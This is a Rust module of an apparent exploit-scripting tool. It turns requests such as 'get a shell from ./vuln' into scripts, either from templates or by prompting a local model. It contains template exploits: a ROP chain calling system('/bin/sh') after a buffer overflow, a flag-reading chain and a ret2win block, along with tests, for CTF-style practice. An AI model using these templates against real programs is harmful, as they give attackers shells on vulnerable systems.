//! Turning a sentence into a first script.
//!
//! Two paths, in this order:
//!
//! 1. A set of phrasings this module knows, which produce a script from a fixed
//!    template. These always work, need no model, and are what `talon nl` uses
//!    for "get a shell from ./vuln".
//! 2. For anything else, the local model server, asked with a description of
//!    the real language. Whatever comes back is parsed before it is returned:
//!    a draft that does not parse is an error, never a file that fails to run.
//!
//! Both paths end in the same check, so no path can hand back code the
//! interpreter cannot read.

use crate::exploit_synth::ExploitSynthesizer;
use crate::parser::parse_script;

/// The phrasings the templates understand, for the help text and the error.
pub const KNOWN_REQUESTS: &[&str] = &[
    "get a shell from ./vuln",
    "read the flag from ./vuln",
    "win ./vuln (call the win function)",
    "connect to 127.0.0.1:1337 and send \"hello\"",
];

pub struct NaturalLanguageProcessor {
    pub synth_generator: ExploitSynthesizer,
}

impl Default for NaturalLanguageProcessor {
    fn default() -> Self {
        Self::new()
    }
}

impl NaturalLanguageProcessor {
    pub fn new() -> Self {
        NaturalLanguageProcessor {
            synth_generator: ExploitSynthesizer::new(),
        }
    }

    /// A script for a sentence, from a template when one fits, otherwise from
    /// the local model. Always parsed before it is returned.
    pub async fn parse_natural_language(&self, input: &str) -> Result<String, String> {
        if let Some(code) = draft(input)? {
            return Ok(code);
        }
        let code = self.model_draft(input).await?;
        checked(&code)
    }

    /// Ask the local model, with a description of the language as it is.
    async fn model_draft(&self, input: &str) -> Result<String, String> {
        let prompt = format!(
            "Write a Talon script for this request: {}\n\n\
             Talon is the language of the `talon` tool. Rules:\n\
             - one statement per line; strings in double quotes\n\
             - a binary is opened with Elf(\"path\") and ROP(\"path\")\n\
             - a chain is built with rop.solve(\"call\", target: elf.plt[\"system\"], args: [\"/bin/sh\"], offset: 40)\n\
             - a process is started with process(\"path\") and driven with recvuntil(p, b\"> \") and sendline(p, payload)\n\
             - an exploit block is: exploit \"path\": with indented goal: shell and offset: 40 lines, then end\n\
             - comments start with #\n\
             Answer with the script only, no explanation and no code fences.",
            input
        );
        let answer = self.synth_generator.complete_text(&prompt, 600).await?;
        Ok(strip_fences(&answer))
    }
}

/// A script from a template, when the sentence matches one this module knows.
/// `None` means no template matched.
pub fn draft(sentence: &str) -> Result<Option<String>, String> {
    let lower = sentence.to_lowercase();
    let target = binary_in(sentence);

    if lower.contains("shell") || lower.contains("exploit") {
        return Ok(Some(shell_script(sentence, &target)));
    }
    if lower.contains("flag") {
        return Ok(Some(flag_script(sentence, &target)));
    }
    if lower.contains("win") || lower.contains("ret2win") {
        return Ok(Some(exploit_block_script(sentence, &target)));
    }
    if let Some((host, port)) = host_and_port(sentence) {
        let payload = quoted_text(sentence).unwrap_or_else(|| "hello".to_string());
        return Ok(Some(connect_script(sentence, &host, port, &payload)));
    }
    Ok(None)
}

/// The script a request produces, or an explanation of what is understood.
pub async fn translate(
    processor: &NaturalLanguageProcessor,
    input: &str,
) -> Result<String, String> {
    let code = processor.parse_natural_language(input).await?;
    checked(&code)
}

/// Parse a draft, and refuse it with the parser's own reason if it does not.
fn checked(code: &str) -> Result<String, String> {
    let code = code.trim();
    if code.is_empty() {
        return Err("the draft was empty".to_string());
    }
    match parse_script(code) {
        Ok(_) => Ok(format!("{}\n", code)),
        Err(reason) => Err(format!(
            "the draft does not parse, so it is not offered: {}\n\n{}",
            reason, code
        )),
    }
}

fn strip_fences(text: &str) -> String {
    let mut out = String::new();
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("```") {
            continue;
        }
        out.push_str(line);
        out.push('\n');
    }
    out.trim().to_string()
}

/// The binary a sentence names, as the user wrote it.
fn binary_in(sentence: &str) -> String {
    for word in sentence.split_whitespace() {
        let cleaned = word.trim_matches(|c| c == '"' || c == '\'' || c == ',' || c == ':');
        if cleaned.starts_with("./")
            || cleaned.starts_with('/')
            || cleaned.starts_with(".\\")
            || cleaned.ends_with(".bin")
        {
            return cleaned.to_string();
        }
    }
    "./vuln".to_string()
}

fn host_and_port(sentence: &str) -> Option<(String, u16)> {
    for word in sentence.split_whitespace() {
        let cleaned = word.trim_matches(|c| c == '"' || c == '\'' || c == ',' || c == ':');
        let Some((host, port)) = cleaned.rsplit_once(':') else {
            continue;
        };
        if host.is_empty() || host.contains('/') {
            continue;
        }
        if let Ok(port) = port.parse::<u16>() {
            return Some((host.to_string(), port));
        }
    }
    None
}

/// The last part of a path: the name a process is started by inside its folder.
fn file_name(path: &str) -> String {
    path.rsplit('/').next().unwrap_or(path).to_string()
}
/// The folder a binary sits in, so the process starts where its files are.
fn folder_of(path: &str) -> String {
    match path.rsplit_once('/') {
        Some((folder, _)) if !folder.is_empty() => folder.to_string(),
        _ => ".".to_string(),
    }
}

fn quoted_text(sentence: &str) -> Option<String> {
    let start = sentence.find('"')?;
    let rest = &sentence[start + 1..];
    let end = rest.find('"')?;
    Some(rest[..end].to_string())
}

fn shell_script(sentence: &str, target: &str) -> String {
    format!(
        r#"# Written from the request: {request}
#
# Read this before running it. The offset below is the one the ret2win-style
# examples use: 40 bytes from a 32-byte buffer to the saved return address.
# Find the real offset for this binary with cyclic() and cyclic_find() on a
# crash before trusting the number.

let path = "{target}"
let elf = Elf(path)
let rop = ROP(path)
print(checksec(path))

let offset = 40
let chain = rop.solve("call", target: elf.plt["system"], args: ["/bin/sh"], offset: offset)
let payload = cyclic(offset) + chain

let p = process("./{binary}", cwd: "{cwd}")
sendline(p, payload)
interactive(p)
"#,
        request = sentence,
        target = target,
        binary = file_name(target),
        cwd = folder_of(target)
    )
}

fn flag_script(sentence: &str, target: &str) -> String {
    format!(
        r#"# Written from the request: {request}
#
# This reads the flag with the binary's own system() call. It needs the string
# below to exist in the binary; elf.search() finds it, and an empty list means
# the binary carries it somewhere else or not at all.

let path = "{target}"
let elf = Elf(path)
let rop = ROP(path)
print(checksec(path))

let command = elf.search(b"/bin/cat flag.txt")[0]
let chain = rop.solve("call", target: elf.plt["system"], args: [command], offset: 40)
let payload = cyclic(40) + chain

let p = process("./{binary}", cwd: "{cwd}")
sendline(p, payload)
print(str(recvuntil(p, b"}}")))
"#,
        request = sentence,
        target = target,
        binary = file_name(target),
        cwd = folder_of(target)
    )
}

fn exploit_block_script(sentence: &str, target: &str) -> String {
    format!(
        r#"# Written from the request: {request}
#
# The exploit block looks for a function in the binary that runs a shell or
# prints the flag, and builds the payload that returns into it. The offset is a
# starting guess, as in the shell draft.

exploit "{target}":
    goal: shell
    offset: 40
end

let p = process("./{binary}", cwd: "{cwd}")
sendline(p, exploit.payload)
print(str(recvuntil(p, b"}}")))
"#,
        request = sentence,
        target = target,
        binary = file_name(target),
        cwd = folder_of(target)
    )
}

fn connect_script(sentence: &str, host: &str, port: u16, payload: &str) -> String {
    format!(
        r#"# Written from the request: {request}
#
# The prompt text is a guess: change the b"> " below to what the service sends
# before it reads input.

let p = connect("{host}", {port})
recvuntil(p, b"> ")
sendline(p, "{payload}")
print(str(recvuntil(p, b"}}")))
"#,
        request = sentence,
        host = host,
        port = port,
        payload = payload
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn every_template_parses(sentence: &str) {
        let code = draft(sentence)
            .expect("a template")
            .expect("a matching template");
        parse_script(&code).unwrap_or_else(|reason| {
            panic!(
                "the draft for {:?} does not parse: {} \n{}",
                sentence, reason, code
            )
        });
    }

    #[test]
    fn a_shell_request_becomes_a_script_that_parses() {
        every_template_parses("get a shell from ./examples/vuln_binary");
    }

    #[test]
    fn a_flag_request_becomes_a_script_that_parses() {
        every_template_parses("read the flag from ./vuln");
    }

    #[test]
    fn a_win_request_becomes_an_exploit_block_that_parses() {
        every_template_parses("win ./ret2win");
    }

    #[test]
    fn a_connect_request_becomes_a_script_that_parses() {
        every_template_parses("connect to 127.0.0.1:1337 and send \"hello\"");
    }

    #[test]
    fn the_shell_draft_uses_the_named_binary() {
        let code = draft("get a shell from ./target_binary").unwrap().unwrap();
        assert!(code.contains("./target_binary"));
        assert!(code.contains("rop.solve(\"call\""));
    }

    #[test]
    fn a_stray_sentence_matches_no_template() {
        assert!(draft("tell me a story about the sea").unwrap().is_none());
    }

    #[test]
    fn a_draft_that_does_not_parse_is_refused() {
        let reason = checked("let x = ").unwrap_err();
        assert!(reason.contains("does not parse"), "reason: {}", reason);
    }

    #[test]
    fn code_fences_are_stripped_from_a_model_answer() {
        let text = "```talon\nlet x = 1\n```";
        assert_eq!(strip_fences(text), "let x = 1");
    }
}
